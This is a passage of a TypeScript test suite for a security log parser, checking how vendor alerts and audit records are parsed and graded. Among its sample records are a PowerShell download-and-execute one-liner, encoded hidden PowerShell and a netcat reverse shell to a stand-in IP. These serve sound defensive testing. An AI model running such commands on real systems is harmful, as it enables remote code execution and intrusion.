  const shadow: any = parseLogLine(
    'type=PATH msg=audit(1687908000.222:901): item=0 name="/etc/shadow" inode=131074 '
    + "dev=fc:01 mode=0100640 ouid=0 ogid=42 nametype=NORMAL");
  ok(shadow?.parserUsed === "auditd",
    `3cz: the PATH record still routes to auditd (got ${shadow?.parserUsed})`);
  ok(shadow?.fields?.targetObject === "/etc/shadow" && shadow?.fields?.filePath === "/etc/shadow",
    `3cz: which file the rule fired on (got ${JSON.stringify(shadow?.fields)})`);
  ok(shadow?.level === "warn",
    `3cz: a rule watching the shadow file did not fire for information (got ${shadow?.level})`);
  // An ordinary path is not a credential store and must stay quiet — the list
  // is explicit, not a guess from free text.
  const ordinary: any = parseLogLine(
    'type=PATH msg=audit(1687908000.222:902): item=0 name="/var/log/app.log" inode=1 '
    + "dev=fc:01 mode=0100644 ouid=0 ogid=0 nametype=NORMAL");
  ok(ordinary?.level === "info" && ordinary?.fields?.targetObject === "/var/log/app.log",
    `3cz: an ordinary path is recorded but not elevated (got ${ordinary?.level})`);
  for (const p of ["/etc/sudoers", "/root/.ssh/authorized_keys", "/etc/ssh/ssh_host_rsa_key"]) {
    const r: any = parseLogLine(
      `type=PATH msg=audit(1687908000.222:903): item=0 name="${p}" inode=1 dev=fc:01 nametype=NORMAL`);
    ok(r?.level === "warn", `3cz: ${p} is a credential or trust store (got ${r?.level})`);
  }

  // klog carries Kubernetes RBAC denials, and they name their principal in the
  // text. Nothing read it, so a service account refused access to SECRETS had
  // no user, no verdict and no target — the three things that make it an
  // access-control event rather than a log line.
  const rbac: any = parseLogLine(
    "E0808 14:22:31.337261    1847 reflector.go:147] k8s.io/client-go/informers/factory.go:150: "
    + 'Failed to watch *v1.Secret: secrets is forbidden: User "system:serviceaccount:payments:default" '
    + 'cannot watch resource "secrets" in API group "" at the cluster scope');
  ok(rbac?.user === "system:serviceaccount:payments:default",
    `3cz: which principal was refused (got ${rbac?.user})`);
  ok(rbac?.action === "block" || rbac?.action === "deny",
    `3cz: "forbidden" is the API server's own decision (got ${rbac?.action})`);
  ok(rbac?.fields?.targetObject === "secrets" && rbac?.fields?.operation === "watch",
    `3cz: what it tried to do, and to what (got ${JSON.stringify(rbac?.fields)})`);
  // An ordinary klog line is not an access-control event and gets no verdict.
  const klogPlain: any = parseLogLine(
    "I0808 14:22:31.337261    1847 shared_informer.go:270] caches populated");
  ok(!klogPlain?.action && !klogPlain?.user,
    `3cz: a routine klog line invents no principal or verdict (got ${klogPlain?.action}/${klogPlain?.user})`);

  // Aqua: the message was the description alone, so a vulnerability finding
  // never named the CVE, the image or the package.
  const aqua: any = parseLogLine(JSON.stringify({ name: "CVE-2024-3094",
    description: "Malicious code was discovered in the upstream tarballs of xz, starting with version 5.6.0.",
    registry: "Docker Hub", image_repository_name: "library/nginx",
    image_name: "docker.io/library/nginx:1.25",
    resource: { type: "package", format: "deb", name: "liblzma5", version: "5.6.0-0.2" },
    os: "debian", aqua_severity: "critical", aqua_score: 10 }));
  ok(/CVE-2024-3094/.test(String(aqua?.message)),
    `3cz: the finding names its CVE (got ${aqua?.message})`);
  ok(aqua?.fields?.findingType === "CVE-2024-3094"
     && aqua?.fields?.packageName === "liblzma5@5.6.0-0.2"
     && aqua?.fields?.targetObject === "docker.io/library/nginx:1.25",
    `3cz: CVE, package and image are columns (got ${JSON.stringify(aqua?.fields)})`);
  ok(aqua?.level === "error",
    `3cz: a critical vulnerability is not informational (got ${aqua?.level})`);
}

// ── 3da. `a || b` where the record carries both, so the richer half is dead ──
//
// Found by re-running the dark-rule sweep: for every realistic corpus record,
// which rules match the RAW line but not the PARSED message? 1412 of the 1440
// shipped rule conditions read `message` — nothing reads `fields.*` — so a fact
// that reaches only a typed column is invisible to every shipped detection.
//
// Five parsers were building their message with a fallback chain (`a || b`,
// `a ?? b`) over facts that are not alternatives at all. Real records carry
// BOTH halves, the first always wins, and the second is dead code that no test
// covered because no test fed it a record with both.
{
  // Defender alerts API: the alert is TITLED "Suspicious PowerShell command
  // line" and carries the command line — and `Title || (…command line…)` chose
  // the title. The alert named after the command line never showed it, so
  // "Encoded PowerShell Execution" (critical, pattern_match, matches `-enc`)
  // was dark against the one alert Defender raises for exactly that.
  const dAlert: any = parseLogLine(JSON.stringify({
    AlertId: "da637852364152340000_-1234567890", Title: "Suspicious PowerShell command line",
    Category: "Execution", Severity: "High", DeviceName: "desktop-4f9a2b.contoso.com",
    AccountName: "m.rossi", FileName: "powershell.exe",
    ProcessCommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgA",
    DetectionSource: "WindowsDefenderAv", Status: "New" }));
  ok(/-enc SQBFAFgA/.test(String(dAlert?.message)),
    `3da: the Defender alert shows the command line it is named after (got ${dAlert?.message})`);
  ok(/Suspicious PowerShell command line/.test(String(dAlert?.message)),
    `3da: …without losing the title (got ${dAlert?.message})`);

  // Same defect, same vendor, different API: Defender XDR keeps the command
  // line in evidence[].processCommandLine and it reached the message nowhere.
  const dXdr: any = parseLogLine(JSON.stringify({
    id: "da637933136289666432_-1349860603", incidentId: 88213,
    title: "Suspicious PowerShell command line", severity: "Medium", category: "Execution",
    status: "New", detectionSource: "WindowsDefenderAtp",
    computerDnsName: "fin-ws-2214.corp.example",
    relatedUser: { userName: "amcguire", domainName: "CORP" },
    evidence: [{ entityType: "Process", fileName: "powershell.exe",
      processCommandLine: "powershell.exe -NoP -NonI -W Hidden -Enc JABzAD0ATgBlAHcA" }] }));
  ok(/-Enc JABzAD0ATgBlAHcA/.test(String(dXdr?.message)),
    `3da: Defender XDR evidence carries the command line into the message (got ${dXdr?.message})`);
  ok(dXdr?.fields?.commandLine === "powershell.exe -NoP -NonI -W Hidden -Enc JABzAD0ATgBlAHcA",
    `3da: …and into a column (got ${JSON.stringify(dXdr?.fields)})`);

  // Proofpoint TAP per-message shape: `threatType` and `classification` are two
  // different facts — the VECTOR and the VERDICT — and the `??` chain read only
  // the first. On a record with threatType="url" and classification="phish" the
  // message said "url", the word *phish* appeared nowhere, and the level test
  // (/malware|phish|ransom/) saw "url" and filed a confirmed, active phishing
  // threat at `warn`.
  const tap: any = parseLogLine(JSON.stringify({
    GUID: "9f3c1b2d8e7a4c0e", classification: "phish", threatID: "9f3c1b2d",
    threatStatus: "active", threatType: "url",
    threatUrl: "http://invoice-payments-secure.example/login",
    messageTime: "2026-08-10T14:20:12.000Z", recipient: ["amcguire@acme.example"],
    sender: "billing@vendor-invoices.example", senderIP: "203.0.113.99",
    subject: "Overdue invoice - action required",
    quarantineFolder: "Phish", quarantineRule: "inbound-phish" }));
  ok(/phish/i.test(String(tap?.message)) && /url/i.test(String(tap?.message)),
    `3da: TAP carries the classification AND the vector (got ${tap?.message})`);
  ok(tap?.level === "error",
    `3da: a confirmed active phish is not a warning (got ${tap?.level})`);
  ok(tap?.fields?.threatClassification === "phish" && tap?.fields?.threatVector === "url",
    `3da: verdict and vector are separate columns (got ${JSON.stringify(tap?.fields)})`);
  // The malicious URL is the pivot for "who else was sent this". The IOC sweep
  // walked threatsInfoMap[] and messageParts[] only, so on this shape — where
  // the URL is at the top level — the record reached storage with no indicator.
  ok((tap?.iocs ?? []).includes("url:http://invoice-payments-secure.example/login"),
    `3da: the phishing URL is an indicator (got ${JSON.stringify(tap?.iocs)})`);

  // A10 TPS: `kv.msg || <the detailed form>` — and every real TPS line carries
  // msg=, so the detailed form was unreachable. The attack class, the port and
  // the mitigation VERDICT were in the record and in no searchable text.
  const a10: any = parseLogLine(
    'a10-tps A10 Thunder: msg="SYN flood detected" attack_type=syn_flood '
    + "src=203.0.113.200 dst=192.0.2.50 vip=192.0.2.50 dst_port=443 action=drop");
  ok(/SYN flood detected/.test(String(a10?.message)),
    `3da: A10 keeps the vendor's own message (got ${a10?.message})`);
  ok(/action=drop/.test(String(a10?.message)) && /dst_port=443/.test(String(a10?.message)),
    `3da: …and the verdict and port it dropped on (got ${a10?.message})`);

  // Signal Sciences: `sigsci_tags` is in the parser's own guard — it recognises
  // the field, then drops it. The tags ARE the detection; `_msgOrSummary` walks
  // scalars, so the array was skipped in silence and a blocked SQL-injection
  // attempt from a sqlmap client was filed at `info`.
  const sigsci: any = parseLogLine(JSON.stringify({
    sigsci_request_id: "r-9001", signal_sciences_site: "www-prod",
    sigsci_tags: ["SQLI", "BACKDOOR"], remoteIP: "203.0.113.9", method: "POST",
    path: "/login", responseCode: 406, agentResponseCode: 406,
    userAgent: "sqlmap/1.7", timestamp: "2026-08-03T10:00:00Z" }));
  ok(/SQLI/.test(String(sigsci?.message)) && /BACKDOOR/.test(String(sigsci?.message)),
    `3da: the SigSci signals reach the message (got ${sigsci?.message})`);
  ok(sigsci?.level === "warn",
    `3da: a blocked SQLi is not informational (got ${sigsci?.level})`);
  ok(sigsci?.fields?.findingType === "SQLI,BACKDOOR",
    `3da: …and a column (got ${JSON.stringify(sigsci?.fields)})`);
  // A tagless, unblocked request must NOT be elevated — the level follows what
  // the agent reported, and an untagged 200 reported nothing.
  const sigsciOk: any = parseLogLine(JSON.stringify({
    sigsci_request_id: "r-9002", signal_sciences_site: "www-prod", sigsci_tags: [],
    remoteIP: "198.51.100.4", method: "GET", path: "/", responseCode: 200,
    agentResponseCode: 200, timestamp: "2026-08-03T10:00:01Z" }));
  ok(sigsciOk?.level === "info",
    `3da: a clean request stays informational (got ${sigsciOk?.level})`);
}

// ── 3db. The parser that deleted the product name, and three more like it ────
//
// Same sweep, further down the list: rules matching the RAW line but not the
// parsed message.
{
  // ADFS built its message as `line.replace(/^.*(ADFS|AD\s*FS)\s*/i, "")`.
  // `^.*` is GREEDY, so it ran to the LAST "adfs" on the line — which on a real
  // record is inside the hostname `adfs-01.corp.example`. Every message began
  // mid-hostname, and because `replace` DELETES what it matched, the literal
  // token "ADFS" was cut out of the retained text along with it.
  //
  // The only shipped rule for this product, "ADFS Authentication Failure",
  // matches on `ADFS.*token.*fail` and `Microsoft-Windows-ADFS.*fail`. It fired
  // ZERO times across the whole corpus, because the parser was deleting the
  // exact token the rule keys on.
  const adfs: any = parseLogLine(
    "Aug  8 14:22:31 adfs-01.corp.example MSWinEventLog\t1\tSecurity\t411\t"
    + "Fri Aug 08 14:22:31 2026\t411\tMicrosoft-Windows-ADFS\tN/A\tN/A\tError\t"
    + "adfs-01.corp.example\tToken Validation Failed\t\tActivity ID: 9f3c1b2d-8e7a-4c0e "
    + "Token of type 'http://schemas.microsoft.com/ws/2006/05/identitymodel/tokens/UserName' "
    + "validation failed. Caller: CORP\\amcguire Client IP: 203.0.113.99 "
    + "Error: ID4063 LogonUser failed: incorrect username or password");
  ok(adfs?.parserUsed === "adfs", `3db: the record still routes to adfs (got ${adfs?.parserUsed})`);
  ok(/Microsoft-Windows-ADFS/.test(String(adfs?.message)),
    `3db: the message keeps the product name its own rule matches on (got ${adfs?.message})`);
  ok(!String(adfs?.message).startsWith("-01."),
    `3db: the message does not begin mid-hostname (got ${String(adfs?.message).slice(0, 40)})`);
  // 300 chars cut the record before its own reason. The reason is the finding:
  // a bad password is a different event from an expired or malformed token.
  ok(/incorrect username or password/.test(String(adfs?.message)),
    `3db: …and reaches the failure reason (got ${String(adfs?.message).slice(-60)})`);

  // Defender alerts API nests artefacts under `Evidence[]` — capital E, a
  // different spelling and shape from the advanced-hunting columns. The alert
  // "Suspicious credential dumping via LSASS access" carries
  // Evidence[{fileName:"procdump64.exe"}] and the message was the title alone.
  // "LSASS Process Memory Accessed" (critical) needs BOTH `lsass` and a dumping
  // indicator — its alternation lists `\bprocdump` — so the rule had one half of
  // its evidence in the title and the other half in an array no rule can read.
  const lsass: any = parseLogLine(JSON.stringify({
    AlertId: "da-991", Title: "Suspicious credential dumping via LSASS access",
    Category: "CredentialAccess", Severity: "High", Status: "New",
    DetectionSource: "WindowsDefenderAtp", ComputerDnsName: "WKS-22.acme.local",
    Evidence: [{ entityType: "Process", fileName: "procdump64.exe",
      sha256: "ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12cd34ef56ab12" }],
    RelatedUser: { userName: "jdoe", domainName: "CORP" } }));
  ok(/procdump64\.exe/.test(String(lsass?.message)),
    `3db: the Evidence[] artefact reaches the message (got ${lsass?.message})`);
  ok(/LSASS/i.test(String(lsass?.message)),
    `3db: …without losing the title (got ${lsass?.message})`);

  // Tenable.ot names the event `event_type`; only `event` was read, so the
  // literal fallback "Vulnerability" ALWAYS won. An unauthorised reprogramming
  // of a Siemens S7-1500 at Purdue level 2 was reported as a vulnerability
  // listing — a different, and far less urgent, event. The parser also guards on
  // purdue_level / controller / firmware_version and then emitted none of them.
  const ot: any = parseLogLine(JSON.stringify({
    asset: "PLC-LINE3-S71500", ip: "10.20.30.41", vendor: "Siemens",
    protocol: "S7Comm", cve: "CVE-2023-38380", severity: "high",
    firmware_version: "V2.9.2", purdue_level: 2,
    event_type: "Unauthorized Configuration Change", controller: "CPU 1516-3 PN/DP" }));
  ok(/Unauthorized Configuration Change/.test(String(ot?.message)),
    `3db: Tenable.ot reports the vendor's own event type (got ${ot?.message})`);
  ok(!/Tenable\.ot: Vulnerability/.test(String(ot?.message)),
    `3db: …not the parser's fallback guess (got ${ot?.message})`);
  ok(ot?.fields?.findingType === "Unauthorized Configuration Change"
     && ot?.fields?.firmwareVersion === "V2.9.2" && ot?.fields?.purdueLevel === "2",
    `3db: the OT facts it guards on become columns (got ${JSON.stringify(ot?.fields)})`);
  // A record with no event_type keeps the old fallback rather than going blank.
  const otPlain: any = parseLogLine(JSON.stringify({
    asset: "PLC-2", ip: "10.20.30.42", vendor: "Siemens", protocol: "S7Comm",
    cve: "CVE-2023-1111", severity: "medium", purdue_level: 2 }));
  ok(/Vulnerability/.test(String(otPlain?.message)),
    `3db: a record with no event type still says what it is (got ${otPlain?.message})`);

  // Barracuda CloudGen parsed the destination port, protocol and matching rule
  // into typed columns and left all three out of the message. A block reading
  // "FWD Blocked  src=… dst=…" does not say WHAT was blocked: 1433 from a
  // hostile source was indistinguishable in searchable text from any other deny.
  const bar: any = parseLogLine(
    "Jul  2 10:17:01 barracuda-fw box_Firewall_Activity: Warn FW BLOC: type=FWD "
    + "proto=TCP srcIF=eth0 srcIP=193.169.255.34 srcPort=40012 dstIP=10.70.1.15 "
    + "dstPort=1433 dstIF=eth1 rule=BLOCKALL info=Blocked reason=GlobalRule "
    + "srcNAT=193.169.255.34 count=1");
  ok(/dport=1433/.test(String(bar?.message)) && /proto=TCP/i.test(String(bar?.message)),
    `3db: the firewall says what it blocked (got ${bar?.message})`);
  ok(/rule=BLOCKALL/.test(String(bar?.message)),
    `3db: …and which rule decided (got ${bar?.message})`);
  ok(!/ {2,}/.test(String(bar?.message)),
    `3db: an absent service leaves no gap in the text (got ${JSON.stringify(bar?.message)})`);
}

// ── 3dc. Text a parser damaged, rather than merely left thin ────────────────
//
// Found by sweeping every realistic record for a message that is visibly
// broken — starting mid-token, ending mid-word, carrying a leftover empty
// assignment, or a gap where a field went missing.
{
  // CloudTrail's `eventSource` — the AWS service that emitted the call —
  // reached `source` and `application` but never the message, and rules match
  // on the message. It is how organizations.amazonaws.com (org-level tampering)
  // is told from iam.amazonaws.com. "AWS Organizations SCP Removed" requires
  // `LeaveOrganization … organizations.amazonaws` and fired ZERO times.
  const scp: any = parseLogLine(JSON.stringify({
    eventVersion: "1.09",
    userIdentity: { type: "IAMUser", arn: "arn:aws:iam::482915031744:user/jmalik",
      accountId: "482915031744", userName: "jmalik" },
    eventTime: "2026-08-08T14:22:31Z", eventSource: "organizations.amazonaws.com",
    eventName: "LeaveOrganization", awsRegion: "us-east-1",
    sourceIPAddress: "198.51.100.24", eventType: "AwsApiCall",
    recipientAccountId: "482915031744" }));
  ok(/organizations\.amazonaws\.com/.test(String(scp?.message)),
    `3dc: CloudTrail names the service that emitted the call (got ${scp?.message})`);
  // The separator was unconditional, so a non-error event left a trailing space
  // or a gap — the visible hole where the FAILED clause would have gone.
  ok(!/ {2,}/.test(String(scp?.message)) && !/\s$/.test(String(scp?.message)),
    `3dc: no gap or trailing space where FAILED would be (got ${JSON.stringify(scp?.message)})`);

  // PowerShell 4104. Three defects in one template.
  const ps: any = parseLogLine(JSON.stringify({
    EventTime: "2026-08-09 14:22:31", Hostname: "FIN-WS-2214",
    Channel: "Microsoft-Windows-PowerShell/Operational", EventID: 4104,
    Severity: "WARNING",
    ScriptBlockText: "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.45/stage2.ps1')",
    ScriptBlockId: "9f3c1b2d", Path: "", UserID: "CORP\\amcguire" }));
  // `path ?? "script block"` — the channel sends `"Path": ""` for an interactive
  // block, and `??` falls back only on null/undefined, so the fallback was
  // unreachable on the shape that needs it and every 4104 rendered a gap.
  ok(/script block/.test(String(ps?.message)) && !/ {2,}/.test(String(ps?.message)),
    `3dc: an empty Path reaches the fallback, not a gap (got ${JSON.stringify(ps?.message)})`);
  // `+ "..."` was appended whether or not anything was cut, so a 78-character
  // script block claimed there was more to find, and handed a responder a
  // command string that is not what ran.
  ok(!/\.\.\.$/.test(String(ps?.message)) && !/…$/.test(String(ps?.message)),
    `3dc: nothing was cut, so nothing claims it was (got ${String(ps?.message).slice(-40)})`);
  ok(/stage2\.ps1'\)$/.test(String(ps?.message)),
    `3dc: …and the script block ends where it really ends (got ${String(ps?.message).slice(-40)})`);
  // A script block that IS longer than the cap must still be marked as cut —
  // 100 characters was well inside a real loader one-liner, so every token past
  // it was unsearchable.
  const long = "Invoke-Expression ('" + "A".repeat(700) + "')";
  const psLong: any = parseLogLine(JSON.stringify({
    EventTime: "2026-08-09 14:22:31", Hostname: "FIN-WS-2214", EventID: 4104,
    ScriptBlockText: long, Path: "", UserID: "CORP\\amcguire" }));
  ok(/…$/.test(String(psLong?.message)),
    `3dc: a genuinely cut script block says so (got ${String(psLong?.message).slice(-30)})`);
  ok(String(psLong?.message).length > 400,
    `3dc: …and the cap is a command line's, not 100 chars (got ${String(psLong?.message).length})`);

  // Windows Defender ships the same event as JSON and as text. The JSON shape of
  // EventID 1116 gets threatName / vendorSeverity / processName columns; the
  // syslog shape got provider and channel and nothing else. The family name is
  // in the message text either way, so no rule was dark — what breaks is a
  // filter on threatName, which returns the JSON-shipped hosts and silently
  // omits the syslog-shipped ones. A partial answer that looks complete.
  const defSyslog: any = parseLogLine(
    "2026-06-27T14:22:31.4560000Z Microsoft-Windows-Windows Defender/Operational "
    + "EventID=1116 Category=Threat Detected: The antimalware platform detected malware "
    + "or other potentially unwanted software. Threat Name: Trojan:Win32/Wacatac.B!ml "
    + "Severity: Severe Category: Trojan Path: file:_C:\\Users\\Public\\update.exe "
    + "Detection User: CONTOSO\\jdoe Action: Quarantine");
  ok(defSyslog?.fields?.threatName === "Trojan:Win32/Wacatac.B!ml",
    `3dc: the syslog shape names the malware family too (got ${JSON.stringify(defSyslog?.fields)})`);
  // Quarantine is what Defender DID about it — a remediation verb, not an
  // outcome — so it is in `remediationAction`.
  ok(defSyslog?.fields?.vendorSeverity === "Severe" && defSyslog?.fields?.remediationAction === "Quarantine"
     && /update\.exe/.test(String(defSyslog?.fields?.filePath)),
    `3dc: …with the severity, the action taken and the file (got ${JSON.stringify(defSyslog?.fields)})`);
  // `Action:`, `Path:` and `Severity:` are far too generic to read off an
  // arbitrary Windows event, so the extraction is scoped to Defender's channel.
  const winOther: any = parseLogLine(
    "2026-06-27T14:22:31.4560000Z Microsoft-Windows-Security-Auditing/Operational "
    + "EventID=4688 A new process has been created. Path: C:\\Windows\\System32\\cmd.exe "
    + "Severity: Information Action: None");
  ok(winOther?.fields?.threatName === undefined && winOther?.fields?.filePath === undefined,
    `3dc: a non-Defender Windows event reads none of it (got ${JSON.stringify(winOther?.fields)})`);

  // …and the rule this surfaced. "Kubernetes Secret Enumeration" matched
  // `secrets` unanchored, which also matches `secretsmanager`, so it was
  // counting AWS Secrets Manager GetSecretValue calls into its per-user
  // threshold: five from one IAM principal would raise a Kubernetes alert on an
  // estate with no Kubernetes at all. It was already doing this before the
  // CloudTrail fix above; the fix would have added a second such record.
  {
    const k8sRule = (OUT_OF_BOX_RULES as any[]).find((r) => r?.name === "Kubernetes Secret Enumeration");
    ok(!!k8sRule, "3dc: the Kubernetes secret rule is still shipped");
    const cond = (k8sRule?.conditions ?? []).find((c: any) => c?.field === "message" && c?.operator === "regex");
    const re = new RegExp(String(cond?.value ?? "").replace(/^\(\?i\)/, ""), "i");
    for (const real of ["list secrets/ ns=kube-system by dev-user code=403",
                        "get secrets/admin-token ns=kube-system by system:serviceaccount:default:app-sa",
                        "AKS Audit: list secrets/? ns=prod user=system:serviceaccount:prod:deployer",
                        'Failed to watch *v1.Secret: secrets is forbidden: User "sa" cannot watch resource']) {
      ok(re.test(real), `3dc: a real Kubernetes secret read still matches (${real.slice(0, 50)})`);
    }
    ok(!re.test("GetSecretValue by arn:aws:iam::111:user/mallory service=secretsmanager.amazonaws.com resource=prod/db"),
      "3dc: AWS Secrets Manager is not Kubernetes");
  }
}

// ── 3dd. The wrong value in a typed column, and the reason nobody kept ──────
//
// Two sweeps. First: a typed column holding something that is not what the
// column means — an address on the wrong end, a `user` that is not a user. That
// is worse than an empty column, because it answers confidently and wrongly.
// (No address inversions were found across the 3194 realistic records.) Second:
// a vendor's own reason or error code reaching neither message nor fields.
{
  // Keycloak sends BOTH `userId=<uuid>` and `username=`, and the chain put the
  // GUID first. The same person was `f47ac10b-58cc-…` on a record carrying a
  // userId and `jsmith` on one that was not — so a brute-force rule grouped by
  // user split one account's failures across two identities, and a search for
  // the human name missed the events that named them.
  const kc: any = parseLogLine(
    "2024-01-15 10:29:00,123 WARN [org.keycloak.events] (default task-1) type=LOGIN_ERROR, "
    + "realmId=master, clientId=account, userId=f47ac10b-58cc-4372-a567-0e02b2c3d479, "
    + "ipAddress=10.60.70.80, error=invalid_user_credentials, username=jsmith");
  ok(kc?.user === "jsmith",
    `3dd: the name is the identity, not the GUID (got ${kc?.user})`);
  ok(kc?.fields?.userId === "f47ac10b-58cc-4372-a567-0e02b2c3d479",
    `3dd: …and the GUID is kept as a join key (got ${JSON.stringify(kc?.fields)})`);
  // `(\S+)` swallowed the delimiter in the comma-delimited form, so every value
  // carried a trailing comma: type "LOGIN_ERROR," realm "master,".
  ok(/\bLOGIN_ERROR\b/.test(String(kc?.message)) && !/,/.test(String(kc?.message)),
    `3dd: no delimiter is captured into a value (got ${kc?.message})`);
  // `error=` is Keycloak's own reason, and it reached nothing. A wrong password
  // and an already-tripped lockout call for different responses.
  ok(/invalid_user_credentials/.test(String(kc?.message))
     && kc?.fields?.failureReason === "invalid_user_credentials",
    `3dd: Keycloak's own reason survives (got ${kc?.message})`);
  // A record with no userId must not invent one, and must still name the user.
  const kcNoId: any = parseLogLine(
    "2026-07-21 08:57:41,880 WARN  [org.keycloak.events] (default task-12) type=LOGIN_ERROR "
    + "realmId=corp clientId=vpn-portal userId=null ipAddress=198.51.100.23 "
    + "error=invalid_user_credentials username=admin");
  ok(kcNoId?.user === "admin" && kcNoId?.fields?.userId === undefined,
    `3dd: userId=null is a sentinel, not an identity (got ${kcNoId?.user}/${JSON.stringify(kcNoId?.fields)})`);

  // Juniper SRX security events spell the protocol `protocol-id`, as an IANA
  // NUMBER. Only `protocol` was read, so the column was blank on every real
  // record and the message rendered a doubled space where it belonged — the
  // visible hole that led here. The policy that made the decision, the service
  // it matched and the SRX's own reason were dropped with it.
  const srx: any = parseLogLine(JSON.stringify({
    "event-time": "2026-07-14T09:12:33.421Z", hostname: "srx-edge-01",
    "event-tag": "RT_FLOW_SESSION_DENY", "source-address": "203.0.113.45",
    "source-port": "51022", "destination-address": "10.4.20.15",
    "destination-port": "445", "service-name": "junos-smb", "protocol-id": "6",
    "policy-name": "deny-inbound-smb", "source-zone-name": "untrust",
    "destination-zone-name": "trust", application: "UNKNOWN", username: "N/A",
    reason: "policy deny" }));
  ok(srx?.protocol === "tcp", `3dd: protocol-id 6 is TCP (got ${srx?.protocol})`);
  ok(!/ {2,}/.test(String(srx?.message)),
    `3dd: no gap where the protocol went missing (got ${JSON.stringify(srx?.message)})`);
  ok(/policy=deny-inbound-smb/.test(String(srx?.message)) && /service=junos-smb/.test(String(srx?.message)),
    `3dd: which policy denied it, and what it matched (got ${srx?.message})`);
  ok(srx?.fields?.policyName === "deny-inbound-smb" && srx?.fields?.failureReason === "policy deny",
    `3dd: …as columns too (got ${JSON.stringify(srx?.fields)})`);
  // `username: "N/A"` is a literal, not a name — filing it would let a
  // groupBy-user rule count unrelated flows as one principal.
  ok(!srx?.user, `3dd: "N/A" is not a user (got ${srx?.user})`);

  // `Image` is a process-name synonym for Sysmon, where it is a filesystem path
  // to the executable. Container tooling spells a CONTAINER IMAGE the same way,
  // and it is not a process: an Aqua runtime block whose actual process was `nc`
  // filed processName="registry.acme.io/payments/api:1.24.3", and a containerd
  // pull failure did the same. A search for processName=nc missed the record.
  const aqua: any = parseLogLine(JSON.stringify({
    id: 4471293, time: 1786110123, category: "runtime_policy", type: "Runtime Policy",
    action: "Block", result: 1, user: "root", control: "Executables Blacklist",
    rule: "block-netcat", reason: "Executable /usr/bin/nc is blacklisted",
    policy_name: "prod-container-runtime", image: "registry.acme.io/payments/api:1.24.3",
    container_name: "payments-api", host_name: "aqua-node-04.acmecorp.com",
    process_name: "nc", cmd: "/usr/bin/nc -e /bin/sh 203.0.113.9 4444" }));
  ok(aqua?.fields?.processName === undefined,
    `3dd: a registry reference is not a process name (got ${aqua?.fields?.processName})`);
  // …and the Sysmon meaning of `Image` must still work — this is a shared
  // helper, and narrowing it must not cost Windows its process name.
  const sysmon: any = parseLogLine(
    "EventID=1 Microsoft-Windows-Sysmon/Operational Image=C:\\Windows\\System32\\cmd.exe "
    + 'CommandLine="cmd.exe /c whoami" User=CORP\\jdoe Computer=WKS-01');
  ok(sysmon?.fields?.processName === "C:\\Windows\\System32\\cmd.exe",
    `3dd: a Sysmon Image is still a process name (got ${sysmon?.fields?.processName})`);

  // JumpCloud sends its own summary in `message` and its reason in `error`, and
  // both were discarded: a failed LDAP bind read "bind user=svc-app
  // service=ldap result=failure", which does not say why.
  const jc: any = parseLogLine(JSON.stringify({
    id: "64def567890abcdef1234567", service: "ldap",
    timestamp: "2026-06-30T23:00:00Z", event_type: "bind", success: false,
    error: "invalid credentials", username: "svc-app", organization: "5f0abc123",
    client_ip: "10.0.20.5", message: "LDAP bind failed" }));
  ok(/invalid credentials/.test(String(jc?.message)),
    `3dd: JumpCloud's own reason survives (got ${jc?.message})`);
  ok(jc?.fields?.failureReason === "invalid credentials",
    `3dd: …as a column (got ${JSON.stringify(jc?.fields)})`);
  // A SUCCESSFUL bind carries no reason and must not gain one.
  const jcOk: any = parseLogLine(JSON.stringify({
    id: "64d", service: "ldap", timestamp: "2026-06-30T23:00:01Z",
    event_type: "bind", success: true, username: "svc-app", client_ip: "10.0.20.5" }));
  ok(!jcOk?.fields?.failureReason && jcOk?.level === "info",
    `3dd: a successful bind invents no failure (got ${JSON.stringify(jcOk?.fields)})`);
}

// ── 3de. The record said which year it was, and the parser guessed anyway ────
//
// Found by sweeping every realistic record for a stored timestamp that matches
// no instant the record states. Nothing was ingest-stamped — that gate already
// holds — but three parsers were reading a YEARLESS RFC-3164 header and
// inferring a year while the same line carried an absolute epoch saying which
// year it was. Each landed a year in the FUTURE: such an event sorts above
// everything forever, can never be joined by a time-windowed correlation, and
// outlives every retention pass.
{
  const yr = (l: string) => { const p: any = parseLogLine(l);
    return p?.timestamp ? new Date(p.timestamp).toISOString() : "(none)"; };

  // Juniper IDP writes `IDP: at <epoch>` — and it agrees with the header to the
  // second, so only the year was ever in question.
  ok(yr("Jul  2 10:31:12 srx340 RT_IDP: IDP_ATTACK_LOG_EVENT: IDP: at 1751452272, "
        + "SIG Attack log <45.146.164.110/40011->10.30.1.100/80> for TCP protocol and "
        + "service HTTP application HTTP by rule 5 of rulebase IPS in policy Recommended. "
        + "attack: repeat=0, action=DROP, threat-severity=HIGH, name=HTTP:SQL:INJECTION")
     === "2025-07-02T10:31:12.000Z",
    `3de: Juniper IDP states its year in the epoch (got ${yr("Jul  2 10:31:12 srx340 RT_IDP: IDP_ATTACK_LOG_EVENT: IDP: at 1751452272, SIG Attack log")})`);

  // Meraki puts its own epoch straight after the hostname.
  ok(yr("Jul  2 10:25:00 meraki-mx 1751451900.556677889 MX84_appliance flows deny "
        + "src=194.147.140.5 dst=10.80.1.10 protocol=tcp sport=39112 dport=3389")
     === "2025-07-02T10:25:00.000Z",
    "3de: Meraki states its year in the epoch after the hostname");

  // Huawei USG session teardown carries BeginTime/EndTime.
  ok(yr("Jul  2 10:15:42 USG6600 %%01SEC/6/SESSION_TEARDOWN(l): IPVer=4, Protocol=tcp, "
        + "SourceIP=10.120.1.10, DestinationIP=124.126.1.20, SourcePort=52344, "
        + "DestinationPort=443, BeginTime=1751450142, EndTime=1751450162, Action=permit.")
     === "2025-07-02T10:15:42.000Z",
    "3de: Huawei USG states its year in BeginTime/EndTime");

  // …and the reason this has to be conservative. An epoch is the only format
  // with no punctuation of its own, so a bare `1[5-9]\d{8}` matches ANY large
  // counter — this repo has already had a Code42 record whose `file_size`
  // became its event time.
  //
  // These decoys are put on a MERAKI-shaped line on purpose. The first draft of
  // this block used a bare syslog line, which routes to `syslog3164-bsd` and
  // never reaches `extractTimestamp` at all — so the assertions passed with the
  // guards deleted, i.e. they were decoration. A line that actually travels the
  // changed path is the only thing that pins it.
  const inferredYear = new Date().getUTCFullYear();
  const decoy = (body: string) =>
    yr(`Jul  2 10:25:00 meraki-mx MX84_appliance flows deny src=194.147.140.5 `
       + `dst=10.80.1.10 protocol=tcp sport=39112 dport=3389 ${body}`);
  // A byte count that lands on a different DATE.
